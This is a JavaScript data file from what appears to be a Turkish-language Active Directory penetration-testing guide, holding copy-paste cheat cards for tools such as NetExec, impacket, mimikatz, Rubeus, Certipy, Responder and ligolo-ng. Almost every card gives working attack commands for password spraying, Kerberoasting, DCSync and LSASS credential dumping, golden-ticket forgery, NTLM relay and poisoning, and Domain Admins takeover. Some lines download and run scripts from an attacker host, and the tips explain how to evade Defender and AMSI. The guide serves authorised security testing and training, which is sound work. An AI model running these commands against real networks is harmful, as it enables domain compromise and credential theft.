/* Section 13 — Araç Cheat-Kartları (cards[], techniques DEĞİL) */
window.GW.push({
  id: "tools",
  num: 13,
  navTitle: "Araç Cheat-Kartları",
  title: "Araç Cheat-Kartları",
  stage: "",
  intro:
    "<p>Bu bölüm bir <strong>referans kutusu</strong> — metodoloji değil, kas hafızası. AD pentest'inde " +
    "aynı 12 aracı sürekli kullanırsın; her kartta o aracın <b>install satırı</b>, en sık geçen " +
    "<b>6-8 komutu</b> ve seni yakan <b>tipik hatası</b> var. Kartlardaki komutlar canlı " +
    "token'larla (<code>$IP</code>, <code>$DC_IP</code>, <code>$DOMAIN</code>, <code>$USER</code>, " +
    "<code>$PASS</code>, <code>$HASH</code>) yazılıdır — panelde doldurunca kopyala-yapıştır çalışır " +
    "(karta tıkla → kopyalanır).</p>" +
    "<p>Kalıcı refleks: önce <b>NetExec</b> ile hızlı doğrula (creds geçerli mi, admin mi), sonra " +
    "<b>BloodHound</b> ile yol çıkar, sonra hedefli araç (Certipy / Rubeus / bloodyAD). " +
    "Metodoloji için [[method]], teknik detay için ilgili bölüme dön.</p>",
  callouts: [
    { kind: "tip", text: "**Genel refleks:** Her araçta önce `-h`/`--help` çalıştır; sürümler arası flag değişir (özellikle `nxc` eski adı `crackmapexec/cme`). Kerberos kullanan her araçta `KRB5CCNAME` ve `/etc/hosts` FQDN + saat senkronu şart — bkz. [[kerberos]]." },
    { kind: "warn", text: "**En çok yakan 3 hata:** (1) `nxc ... --local-auth` unutmak → domain hesabı sanıp lokal SAM'e vurursun; (2) Certipy/Rubeus'ta **clock skew** (`KRB_AP_ERR_SKEW`) → `sudo ntpdate $DC_IP`; (3) hash formatı: Pass-the-Hash **NT** hash ister (`aad3b...:NT`), tam LM:NT verirsen bazı araçlar patlar." }
  ],
  tables: [
    {
      title: "Hangi işi hangi araç yapar — hızlı seçim",
      headers: ["İhtiyaç", "Birincil Araç", "Alternatif", "Bölüm"],
      rows: [
        ["Cred/hash doğrula, spray, admin mi?", "**NetExec** (`nxc`)", "kerbrute, rpcclient", "[[enum]]"],
        ["Domain'i grafla, yol bul", "**BloodHound + SharpHound**", "bloodhound-python, soaphound", "[[enum]]"],
        ["Kerberoast / AS-REP / secretsdump", "**impacket** suite", "Rubeus, nxc", "[[kerberos]] · [[dumping]]"],
        ["ADCS enum + ESC exploit", "**Certipy**", "certutil, PowerView", "[[adcs]]"],
        ["Windows host içi Kerberos abuse", "**Rubeus**", "Mimikatz kerberos::", "[[delegation]]"],
        ["LSASS / DCSync / SAM dump", "**mimikatz**", "impacket-secretsdump, nanodump", "[[dumping]]"],
        ["ACL abuse (Linux'tan)", "**bloodyAD**", "impacket (dacledit/owneredit), PowerView", "[[acl]]"],
        ["WinRM shell (cred/hash ile)", "**evil-winrm**", "nxc winrm, impacket-wmiexec", "[[dumping]]"],
        ["Host içi AD recon/abuse (PS)", "**PowerView**", "AD module, SharpView", "[[domainpriv]]"],
        ["LLMNR/NBNS poison + relay", "**Responder**", "ntlmrelayx, mitm6", "[[preauth]]"],
        ["Pivot / port fwd (SOCKS)", "**ligolo-ng**", "chisel, sshuttle", "[[pivoting]]"]
      ]
    }
  ],
  cards: [
    {
      name: "NetExec (nxc) — İsviçre çakısı",
      install: "pipx install git+https://github.com/Pennyw0rth/NetExec  # eski: crackmapexec/cme",
      commands: [
        "# 1) cred/hash doğrula (geçerli mi? Pwn3d! = lokal admin)\nnxc smb $DC_IP -u $USER -p '$PASS'\nnxc smb $DC_IP -u $USER -H $HASH",
        "# 2) LOKAL hesap doğrula — --local-auth UNUTMA!\nnxc smb $IP -u administrator -H $HASH --local-auth",
        "# 3) password spray (tek parola, kullanıcı listesi) + lockout'a dikkat\nnxc smb $DC_IP -u users.txt -p '$PASS' --continue-on-success",
        "# 4) null / guest ile share + kullanıcı enum\nnxc smb $DC_IP -u '' -p '' --shares\nnxc smb $DC_IP -u guest -p '' --users --rid-brute 10000",
        "# 5) BloodHound topla (LDAP üstünden, SharpHound gerekmez)\nnxc ldap $DC_IP -u $USER -p '$PASS' --bloodhound --collection All --dns-server $DC_IP",
        "# 6) Kerberoast + AS-REP roast tek satır\nnxc ldap $DC_IP -u $USER -p '$PASS' --kerberoasting kroast.txt\nnxc ldap $DC_IP -u users.txt -p '' --asreproast asrep.txt",
        "# 7) SAM/LSA/DCSync dump (admin cred ile)\nnxc smb $IP -u $USER -p '$PASS' --sam --lsa\nnxc smb $DC_IP -u $USER -p '$PASS' --ntds  # DCSync",
        "# 8) komut çalıştır (birden çok exec metodu)\nnxc smb $IP -u $USER -p '$PASS' -x 'whoami' --exec-method smbexec"
      ],
      gotchas: "En sık hata: **domain hesabını `--local-auth` ile denemek** (veya tersi) → yanlış kimlik doğrulama düzlemi, hep FAIL görürsün. `Pwn3d!` = admin; sadece yeşil `[+]` = geçerli ama admin değil. Spray'de `--continue-on-success` koy yoksa ilk hitte durur; **lockout** için önce `nxc ... --pass-pol` ile politikayı oku. Kerberos için `-k` + FQDN (`$DC_HOST`) gerekir, IP ile `-k` patlar."
    },
    {
      name: "impacket-suite — Python AD çekirdeği",
      install: "pipx install impacket   # araçlar: impacket-<isim> veya <isim>.py",
      commands: [
        "# 1) secretsdump — NTDS/SAM/LSA (uzak DCSync veya lokal)\nimpacket-secretsdump '$DOMAIN/$USER:$PASS'@$DC_IP\nimpacket-secretsdump '$DOMAIN/$USER'@$DC_IP -hashes :$HASH  # PtH",
        "# 2) Kerberoast — SPN'li hesapların TGS'i (hashcat 13100)\nimpacket-GetUserSPNs '$DOMAIN/$USER:$PASS' -dc-ip $DC_IP -request -outputfile kroast.txt",
        "# 3) AS-REP roast — preauth kapalı hesaplar (hashcat 18200)\nimpacket-GetNPUsers '$DOMAIN/' -usersfile users.txt -dc-ip $DC_IP -no-pass -format hashcat",
        "# 4) shell — psexec / wmiexec / smbexec (gürültü: psexec>wmiexec)\nimpacket-wmiexec '$DOMAIN/$USER:$PASS'@$IP\nimpacket-psexec '$DOMAIN/$USER'@$IP -hashes :$HASH",
        "# 5) targetedKerberoast — GenericWrite ile SPN ekle+roast+sil\nimpacket-GetUserSPNs '$DOMAIN/$USER:$PASS' -dc-ip $DC_IP -request-user victim",
        "# 6) getTGT — TGT al, KRB5CCNAME'e koy (Pass-the-Ticket)\nimpacket-getTGT '$DOMAIN/$USER:$PASS' -dc-ip $DC_IP\nexport KRB5CCNAME=$USER.ccache",
        "# 7) ticketer — Golden/Silver ticket forge (krbtgt hash ile)\nimpacket-ticketer -nthash $HASH -domain-sid $DOMAIN_SID -domain $DOMAIN administrator",
        "# 8) ntlmrelayx — SMB signing OFF iken relay (LDAP/SMB/ADCS)\nimpacket-ntlmrelayx -t ldaps://$DC_IP --delegate-access -smb2support"
      ],
      gotchas: "**Domain/user formatı** en sık patlatan yer: `DOMAIN/user:pass@host` — `/` domain ayırıcı, `@` host. PtH'de `-hashes LM:NT` ister; LM yoksa `-hashes :NT` (baştaki iki nokta ZORUNLU). Kerberos (`-k -no-pass`) kullanırken `KRB5CCNAME` set + `/etc/hosts` FQDN + saat senkron şart; IP ile `-k` çalışmaz. `secretsdump` uzak DCSync için hedefin **DC** olması ve hesabın DCSync (Replicating Directory Changes) hakkı olması gerekir."
    },
    {
      name: "BloodHound + SharpHound — grafik saldırı yolu",
      install: "pipx install bloodhound-ce  # veya legacy: pip install bloodhound (python collector)",
      commands: [
        "# 1) Linux collector (host'a dokunmadan, LDAP/cred ile)\nbloodhound-python -d $DOMAIN -u $USER -p '$PASS' -ns $DC_IP -c All --zip",
        "# 2) Kerberos ile collector (parolasız, ccache)\nbloodhound-python -d $DOMAIN -u $USER -k -no-pass -ns $DC_IP -c All --zip",
        "# 3) SharpHound.exe (Windows host içinden)\n.\\SharpHound.exe -c All --zipfilename bh.zip --domaincontroller $DC_IP",
        "# 4) SharpHound PowerShell varyantı\nIEX(New-Object Net.WebClient).DownloadString('http://$LHOST/SharpHound.ps1'); Invoke-BloodHound -CollectionMethod All",
        "# 5) nxc ile topla (ayrı collector gerekmez)\nnxc ldap $DC_IP -u $USER -p '$PASS' --bloodhound --collection All --dns-server $DC_IP",
        "# 6) sadece oturum/ACL topla (hızlı, gürültüsüz güncelleme)\nbloodhound-python -d $DOMAIN -u $USER -p '$PASS' -ns $DC_IP -c Session,ACL --zip",
        "# 7) DB'yi başlat (CE — docker compose)\ncurl -L https://ghst.ly/getbhce | docker compose -f - up  # arayüz: localhost:8080",
        "# 8) ZIP'i UI'a yükle → Owned işaretle → Pathfinding çalıştır\n# UI: sağ üst Upload → node sağ tık 'Mark as Owned'"
      ],
      gotchas: "**CE vs Legacy** ayrımı: BloodHound Community Edition ZIP formatı ve Cypher'ı farklı; SharpHound sürümünü UI ile eşleştir yoksa 'no data'. Collector çalışıyor ama boş dönüyorsa: DNS (`-ns $DC_IP`) veya saat/FQDN sorunu. Owned node işaretlemeyi UNUTMA — 'Shortest path from Owned' sorguları buna dayanır. Session verisi eskir; DA yolu için son SharpHound'u tekrar çalıştır. Bkz. [[enum]]."
    },
    {
      name: "Certipy — ADCS enum + ESC exploit",
      install: "pipx install certipy-ad",
      commands: [
        "# 1) tüm CA/template enum + zafiyet bul (ESC1-8 işaretler)\ncertipy-ad find -u $USER@$DOMAIN -p '$PASS' -dc-ip $DC_IP -stdout -vulnerable",
        "# 2) ESC1 — SAN'a admin koyarak sertifika iste\ncertipy-ad req -u $USER@$DOMAIN -p '$PASS' -dc-ip $DC_IP -ca CA-NAME -template VulnTemplate -upn administrator@$DOMAIN",
        "# 3) sertifika ile TGT + NT hash al (PKINIT → UnPAC-the-hash)\ncertipy-ad auth -pfx administrator.pfx -dc-ip $DC_IP",
        "# 4) ESC8 — NTLM relay HTTP enrollment endpoint'e\ncertipy-ad relay -target 'http://$CA_HOST/certsrv/certfnsh.asp' -template DomainController",
        "# 5) Shadow Credentials (ESC bağımsız — msDS-KeyCredentialLink yazma)\ncertipy-ad shadow auto -u $USER@$DOMAIN -p '$PASS' -account victim -dc-ip $DC_IP",
        "# 6) hash/Kerberos ile enum (parolasız)\ncertipy-ad find -u $USER@$DOMAIN -hashes :$HASH -dc-ip $DC_IP -stdout -vulnerable",
        "# 7) ESC4 — zayıf template ACL'ini ESC1'e çevir (template düzenle)\ncertipy-ad template -u $USER@$DOMAIN -p '$PASS' -template VulnTemplate -save-old",
        "# 8) pfx'ten ayrı ayrı key/cert çıkar (evil-winrm cert auth için)\ncertipy-ad cert -pfx administrator.pfx -nokey -out user.crt"
      ],
      gotchas: "**Clock skew #1 katil:** `KRB_AP_ERR_SKEW` görürsen `sudo ntpdate $DC_IP` (veya `sudo timedatectl set-ntp off; sudo ntpdate ...`). `auth` adımında hash gelmiyorsa hedef hesapta UPN eşleşmesi/sertifika mapping problemi olabilir (StrongCertificateBindingEnforcement — 2023 sonrası patch'te SID extension gerekir). `find` boşsa `-dc-ip` + LDAP portu (636) erişimini teyit et. Detay: [[adcs]]."
    },
    {
      name: "Rubeus — Windows host içi Kerberos",
      install: "# derlenmiş .exe taşı ya da GhostPack'ten derle (C#/.NET)",
      commands: [
        "# 1) Kerberoast — SPN hesapları TGS (hashcat 13100)\n.\\Rubeus.exe kerberoast /outfile:kroast.txt /nowrap",
        "# 2) AS-REP roast — preauth kapalı hesaplar (hashcat 18200)\n.\\Rubeus.exe asreproast /format:hashcat /nowrap",
        "# 3) TGT iste + belleğe enjekte (Pass-the-Ticket)\n.\\Rubeus.exe asktgt /user:$USER /password:$PASS /domain:$DOMAIN /ptt",
        "# 4) hash ile TGT (overpass-the-hash)\n.\\Rubeus.exe asktgt /user:$USER /rc4:$HASH /domain:$DOMAIN /ptt",
        "# 5) S4U — constrained delegation abuse (protocol transition)\n.\\Rubeus.exe s4u /user:svc$ /rc4:$HASH /impersonateuser:administrator /msdsspn:cifs/$TARGET /ptt",
        "# 6) unconstrained — TGT'leri topla (monitor + printerbug ile)\n.\\Rubeus.exe monitor /interval:5 /nowrap",
        "# 7) tgtdeleg — mevcut oturumdan TGT çıkar (yetki gerekmez)\n.\\Rubeus.exe tgtdeleg /nowrap",
        "# 8) triage — bellekteki tüm ticket'ları listele\n.\\Rubeus.exe triage"
      ],
      gotchas: "**AMSI + AV** Rubeus.exe'yi anında yakalar → obfuscate/rename et, in-memory (`execute-assembly`) çalıştır ya da AMSI bypass uygula. `/nowrap` koymazsan hash satır kırılır ve hashcat parse edemez. S4U'da SPN'i (`/msdsspn`) doğru servis/host yaz (`cifs/host.fqdn`), aksi halde ticket işe yaramaz. Ticket enjekte ettikten sonra `klist` ile doğrula. Delegation detayı: [[delegation]]."
    },
    {
      name: "mimikatz — kimlik bilgisi çıkarma",
      install: "# derlenmiş x64 mimikatz.exe (Invoke-Mimikatz.ps1 in-memory de olur)",
      commands: [
        "# 1) LSASS'tan plaintext + NT hash (yetki yükselt)\nprivilege::debug\nsekurlsa::logonpasswords",
        "# 2) DCSync — krbtgt / herhangi kullanıcının hash'i (DA/repl hakkı)\nlsadump::dcsync /domain:$DOMAIN /user:krbtgt",
        "# 3) Pass-the-Hash — hash ile yeni process\nsekurlsa::pth /user:administrator /domain:$DOMAIN /ntlm:$HASH /run:powershell",
        "# 4) Golden Ticket (krbtgt hash + domain SID)\nkerberos::golden /user:administrator /domain:$DOMAIN /sid:$DOMAIN_SID /krbtgt:$HASH /ptt",
        "# 5) SAM + LSA secrets (lokal, offline hive'lardan da)\nlsadump::sam\nlsadump::secrets",
        "# 6) DPAPI master key + korumalı sırlar\nsekurlsa::dpapi",
        "# 7) ekchange / cached domain creds (mscash - hashcat 2100)\nlsadump::cache",
        "# 8) ticket'ları dışa aktar (Pass-the-Ticket için)\nsekurlsa::tickets /export"
      ],
      gotchas: "**Defender mimikatz'ı imzadan tanır** — diske yazma; `Invoke-Mimikatz` in-memory, string obfuscation veya nanodump/comsvcs ile LSASS dump alıp offline `sekurlsa::minidump lsass.dmp` yap. `sekurlsa::` komutları SYSTEM/debug ister → önce `privilege::debug` (FAIL derse zaten admin değilsin). x86/x64 mimatch → hash boş gelir, hedef mimarisini kullan. LSASS PPL korumalıysa `!+`/`!processprotect` (driver) gerekir. Dump detayı: [[dumping]]."
    },
    {
      name: "kerbrute — Kerberos user enum + spray",
      install: "# GitHub release binary: ropnop/kerbrute (Go)",
      commands: [
        "# 1) kullanıcı adı enum (kilitlenmez! preauth öncesi, gürültüsüz)\nkerbrute userenum -d $DOMAIN --dc $DC_IP users.txt",
        "# 2) password spray (tek parola, tüm kullanıcılar)\nkerbrute passwordspray -d $DOMAIN --dc $DC_IP users.txt '$PASS'",
        "# 3) tek kullanıcı brute (parola listesi — lockout riski!)\nkerbrute bruteuser -d $DOMAIN --dc $DC_IP passwords.txt $USER",
        "# 4) user:pass kombo listesi dene\nkerbrute bruteforce -d $DOMAIN --dc $DC_IP combos.txt",
        "# 5) enum + geçerli bulunanları dosyaya yaz\nkerbrute userenum -d $DOMAIN --dc $DC_IP users.txt -o valid_users.txt",
        "# 6) statistiksel isim listesiyle (jsmith.txt vb.)\nkerbrute userenum -d $DOMAIN --dc $DC_IP /usr/share/seclists/Usernames/Names/names.txt",
        "# 7) AS-REP kaçağı — enum sırasında preauth-kapalı yakala\n# kerbrute userenum çıktısında [+] VALID + 'has no pre auth' notuna bak → GetNPUsers",
        "# 8) hız/thread ayarı (DC'yi yormamak için)\nkerbrute passwordspray -d $DOMAIN --dc $DC_IP users.txt '$PASS' -t 5"
      ],
      gotchas: "**userenum kilitlemez** (sadece AS-REQ, yanlış parola denemez) ama **passwordspray/bruteuser lockout tetikler** → önce `nxc ... --pass-pol` ile lockout threshold+observation window oku, spray'i pencereye böl. `--dc` FQDN yerine IP verebilirsin ama `-d` doğru realm olmalı (büyük/küçük harf duyarsız değil ama tam yaz). Enum'da 'has no pre auth' notu = doğrudan AS-REP roast fırsatı → [[preauth]]."
    },
    {
      name: "Responder — LLMNR/NBT-NS/mDNS zehirleme",
      install: "apt install responder   # veya git clone lgandx/Responder",
      commands: [
        "# 1) temel zehirleme (Analyze ile önce sadece dinle - gürültüsüz)\nsudo responder -I tun0 -A   # -A = analyze, hiçbir şey zehirlemez",
        "# 2) aktif zehirleme (NetNTLMv2 topla - hashcat 5600)\nsudo responder -I tun0 -w -v",
        "# 3) yakalanan hash'ler burada\ncat /usr/share/responder/logs/*NTLMv2*.txt   # -> hashcat -m 5600",
        "# 4) SMB/HTTP kapat → ntlmrelayx'e devret (relay için şart)\n# /etc/responder/Responder.conf: SMB = Off, HTTP = Off\nsudo responder -I tun0 -rdwv",
        "# 5) WPAD ile HTTP auth zorla (proxy autoconfig)\nsudo responder -I tun0 -wv   # WPAD default açık",
        "# 6) DHCP/DNS mitm6 ile birlikte (IPv6 takeover)\nsudo mitm6 -d $DOMAIN & sudo responder -I tun0 -wv",
        "# 7) yakalanan hash'i kır\nhashcat -m 5600 ntlmv2.txt /usr/share/wordlists/rockyou.txt",
        "# 8) relay zinciri: Responder (SMB/HTTP off) + ntlmrelayx -t\nsudo impacket-ntlmrelayx -tf targets.txt -smb2support"
      ],
      gotchas: "**Relay yaparken SMB ve HTTP sunucularını `Responder.conf`'ta KAPAT** yoksa Responder hash'i kendi yakalar, ntlmrelayx'e gitmez. NetNTLMv2 **Pass-the-Hash yapılamaz** (challenge-response) — sadece kırılır (5600) ya da relay edilir. Zehirleme lab/yetkili ağda: prod'da tehlikeli/gürültülü. Hedefin SMB signing'i ON ise relay başarısız → önce `nxc ... --gen-relay-list` ile signing-off hedefleri bul. Bkz. [[preauth]]."
    },
    {
      name: "bloodyAD — Linux'tan ACL/nesne abuse",
      install: "pipx install bloodyAD",
      commands: [
        "# 1) genel bağlantı + kullanıcı bilgisi oku\nbloodyAD -d $DOMAIN -u $USER -p '$PASS' --host $DC_IP get object $USER",
        "# 2) ForceChangePassword — parola sıfırla (GenericAll/User-Force-Change)\nbloodyAD -d $DOMAIN -u $USER -p '$PASS' --host $DC_IP set password victim 'NewP@ss123!'",
        "# 3) Shadow Credentials ekle (GenericWrite/AddKeyCredentialLink)\nbloodyAD -d $DOMAIN -u $USER -p '$PASS' --host $DC_IP add shadowCredentials victim",
        "# 4) GenericAll grup → kendini gruba ekle (ör. Domain Admins)\nbloodyAD -d $DOMAIN -u $USER -p '$PASS' --host $DC_IP add groupMember 'Domain Admins' $USER",
        "# 5) DCSync hakkı ver (WriteDacl DC objesinde)\nbloodyAD -d $DOMAIN -u $USER -p '$PASS' --host $DC_IP add dcsync $USER",
        "# 6) SPN ekle (targeted Kerberoast için, GenericWrite)\nbloodyAD -d $DOMAIN -u $USER -p '$PASS' --host $DC_IP set object victim servicePrincipalName -v 'fake/svc'",
        "# 7) RBCD — msDS-AllowedToActOnBehalf yaz (resource-based deleg.)\nbloodyAD -d $DOMAIN -u $USER -p '$PASS' --host $DC_IP add rbcd $TARGET$ attacker$",
        "# 8) Kerberos ile (parolasız) ve LDAPS zorla\nbloodyAD -d $DOMAIN -u $USER -k --host $DC_HOST --dc-ip $DC_IP get writable"
      ],
      gotchas: "**`get writable`** altın komut — sana yazma hakkın olan tüm nesneleri listeler, ACL yolunu BloodHound'suz gösterir. Parola set ederken domain **parola politikasına uy** (complexity/length) yoksa `WILL_NOT_PERFORM` alırsın. LDAPS (636) bazı yazma işlemleri için zorunlu — plain LDAP `set password` reddedebilir (`--host` yerine `ldaps://` dene). Kerberos modda (`-k`) `--dc-ip` + FQDN + ccache şart. ACL zinciri: [[acl]]."
    },
    {
      name: "evil-winrm — WinRM interaktif shell",
      install: "gem install evil-winrm   # veya pipx/rvm; Kali'de hazır",
      commands: [
        "# 1) parola ile shell (5985 açık + Remote Management Users)\nevil-winrm -i $IP -u $USER -p '$PASS'",
        "# 2) Pass-the-Hash (NT hash ile, parola gerekmez)\nevil-winrm -i $IP -u $USER -H $HASH",
        "# 3) sertifika (ADCS PKINIT sonrası .crt/.key) ile\nevil-winrm -i $IP -u $USER -c user.crt -k user.key -S",
        "# 4) Kerberos ticket ile (ccache + FQDN + saat senkron)\nexport KRB5CCNAME=$USER.ccache; evil-winrm -i $DC_HOST -r $DOMAIN",
        "# 5) yükleme/indirme (shell içinde)\nupload /home/kali/tools/winPEASx64.exe\ndownload C:\\Users\\Administrator\\Desktop\\proof.txt",
        "# 6) bellekten .NET assembly çalıştır (AMSI dikkat)\nInvoke-Binary /opt/SharpHound.exe\nBypass-4MSI",
        "# 7) yerel PS script'lerini menüden yükle\nevil-winrm -i $IP -u $USER -H $HASH -s /opt/scripts/  # sonra: <script>.ps1",
        "# 8) SSL/5986 ise -S bayrağı\nevil-winrm -i $IP -u $USER -p '$PASS' -S -P 5986"
      ],
      gotchas: "Kullanıcı **'Remote Management Users'** grubunda veya admin değilse 5985 açık olsa da `Authorization` hatası alırsın → BloodHound'da `CanPSRemote` kontrol et. `-H` **tam LM:NT değil sadece NT** hash ister. Kerberos modda host'a **IP değil FQDN** ile bağlan (`-i $DC_HOST`) + `/etc/hosts` + `KRB5CCNAME`. `Bypass-4MSI` gürültülüdür ve her sürümde çalışmaz. Shell donuyorsa `-S` (SSL) veya port (`-P`) yanlış olabilir."
    },
    {
      name: "PowerView — host içi PowerShell AD recon/abuse",
      install: "IEX(New-Object Net.WebClient).DownloadString('http://$LHOST/PowerView.ps1')  # PowerSploit",
      commands: [
        "# 1) domain + kullanıcı/grup enum\nGet-DomainUser -Identity $USER -Properties * \nGet-DomainGroupMember 'Domain Admins'",
        "# 2) Kerberoastable + AS-REP roastable bul\nGet-DomainUser -SPN | select samaccountname\nGet-DomainUser -PreauthNotRequired | select samaccountname",
        "# 3) delegation (unconstrained / constrained / RBCD)\nGet-DomainComputer -Unconstrained | select name\nGet-DomainUser -TrustedToAuth | select samaccountname,msds-allowedtodelegateto",
        "# 4) ACL avı — kimin neye hakkı var (interesting ACL)\nFind-InterestingDomainAcl -ResolveGUIDs | ? {$_.IdentityReferenceName -eq '$USER'}",
        "# 5) ForceChangePassword abuse (parola sıfırla)\n$p = ConvertTo-SecureString 'NewP@ss1!' -AsPlainText -Force\nSet-DomainUserPassword -Identity victim -AccountPassword $p",
        "# 6) gruba üye ekle (GenericAll/WriteMembers)\nAdd-DomainGroupMember -Identity 'Domain Admins' -Members $USER",
        "# 7) SPN ekle (targeted Kerberoast) / GenericWrite\nSet-DomainObject -Identity victim -Set @{serviceprincipalname='fake/svc'}",
        "# 8) oturum/erişim avı — nereye admin'im, kim nerede login\nFind-LocalAdminAccess\nGet-DomainUser -Identity $USER | Get-DomainObjectAcl"
      ],
      gotchas: "PowerView **AMSI/Defender ile flag'lenir** → in-memory IEX + AMSI bypass ya da rename/obfuscate. Dev-branch (`PowerView.ps1` dev) fonksiyon adları klasikten farklı (`Get-DomainUser` vs eski `Get-NetUser`) — hata alırsan iki isimi de dene. `Find-InterestingDomainAcl -ResolveGUIDs` yavaştır büyük domainde; filtrele. Yazma işlemleri (Set/Add) hedef ACL'ine bağlı, `WILL_NOT_PERFORM` = hakkın yok. Detay: [[domainpriv]]."
    },
    {
      name: "ligolo-ng — pivot / tünel (SOCKS'suz reverse)",
      install: "# GitHub release: nicocha30/ligolo-ng — proxy (attacker) + agent (target)",
      commands: [
        "# 1) attacker: TUN arayüzü + proxy başlat\nsudo ip tuntap add user $(whoami) mode tun ligolo\nsudo ip link set ligolo up\n./proxy -selfcert -laddr 0.0.0.0:11601",
        "# 2) target (pivot host): agent'ı çalıştır, proxy'e bağlan\n./agent -connect $LHOST:11601 -ignore-cert",
        "# 3) proxy konsolunda: session seç + tünel başlat\nsession        # bağlı agent'ı seç\nstart          # tüneli aç",
        "# 4) iç ağ subnet'ini TUN'a route et (attacker'da)\nsudo ip route add 10.10.20.0/24 dev ligolo",
        "# 5) artık iç host'lara DOĞRUDAN eriş (nmap, nxc çalışır)\nnxc smb 10.10.20.0/24\nnmap -sT -Pn 10.10.20.5",
        "# 6) reverse port forward (iç → attacker'a servis geri getir)\n# proxy konsolu:\nlistener_add --addr 0.0.0.0:1389 --to 127.0.0.1:1389 --tcp",
        "# 7) attacker servisini pivot'a aç (relay/responder için)\n# ör. iç makine attacker'ın 445'ine ulaşsın:\nlistener_add --addr 0.0.0.0:445 --to 127.0.0.1:445",
        "# 8) çift pivot (agent zinciri) — ikinci ağ için tekrar route\nsudo ip route add 10.10.30.0/24 dev ligolo"
      ],
      gotchas: "**TUN arayüzü + `ip route`** kurmayı unutma — agent bağlanır ama route yoksa iç ağa paket gitmez. Attacker tarafında `nmap` **`-sT` (TCP connect)** kullan; `-sS` (SYN) ham soket TUN üstünden çalışmaz. `-selfcert`/`-ignore-cert` sadece lab için; agent'ı hedefe taşırken mimari (linux/windows, x64) doğru binary. Çok pivot'ta subnet'ler çakışmasın. reverse servis (Responder/relay) için `listener_add` şart. Pivot metodolojisi: [[pivoting]]."
    },
    {
      name: "BloodHound Cypher (Dog Whisperer)",
      install: "# BloodHound UI → sol menü Cypher sekmesi → sorguyu yapıştır (raw query)",
      commands: [
        "# 1) Owned'dan Domain Admins'e en kısa yol (altın sorgu)\nMATCH p=shortestPath((n {owned:true})-[*1..]->(m:Group)) WHERE m.name STARTS WITH 'DOMAIN ADMINS' RETURN p",
        "# 2) herhangi bir yerden Domain Admins'e en kısa yollar\nMATCH p=shortestPath((n)-[*1..]->(m:Group {name:'DOMAIN ADMINS@'+$DOMAIN})) RETURN p LIMIT 25",
        "# 3) Kerberoastable kullanıcılar (SPN'li, non-machine)\nMATCH (u:User {hasspn:true}) RETURN u.name, u.serviceprincipalnames ORDER BY u.name",
        "# 4) AS-REP roastable (preauth kapalı)\nMATCH (u:User {dontreqpreauth:true}) RETURN u.name",
        "# 5) Unconstrained delegation host/user (yüksek değer)\nMATCH (c {unconstraineddelegation:true}) WHERE NOT c.name STARTS WITH 'DC' RETURN c.name",
        "# 6) DCSync yapabilenler (DS-Replication hakları)\nMATCH p=(n)-[:DCSync|GetChanges|GetChangesAll*1..]->(d:Domain) RETURN p",
        "# 7) Owned prensiplerin ilk-hop çıkış hakları (outbound abuse)\nMATCH p=(n {owned:true})-[r]->(m) WHERE type(r) <> 'MemberOf' RETURN p",
        "# 8) Kerberoastable → DA yolu olanlar (öncelik sırası)\nMATCH p=shortestPath((u:User {hasspn:true})-[*1..]->(g:Group {name:'DOMAIN ADMINS@'+$DOMAIN})) RETURN p"
      ],
      gotchas: "Bunlar **SQL değil Neo4j Cypher** — BloodHound Cypher kutusuna aynen yapıştır. Grup adları **BÜYÜK HARF + `@DOMAIN`** formatında saklanır (`DOMAIN ADMINS@CORP.LOCAL`); harf/domain uyuşmazsa 0 sonuç. Owned sorguları için node'ları önce UI'da 'Mark as Owned' işaretle (`owned:true`). CE ve Legacy edge isimleri farklı olabilir (`DCSync` vs `GetChangesAll`) — sürümüne göre ayarla. `shortestPath` çok büyük domainde ağırdır, `LIMIT` koy. Referans: The Dog Whisperer's Handbook."
    }
  ]
});
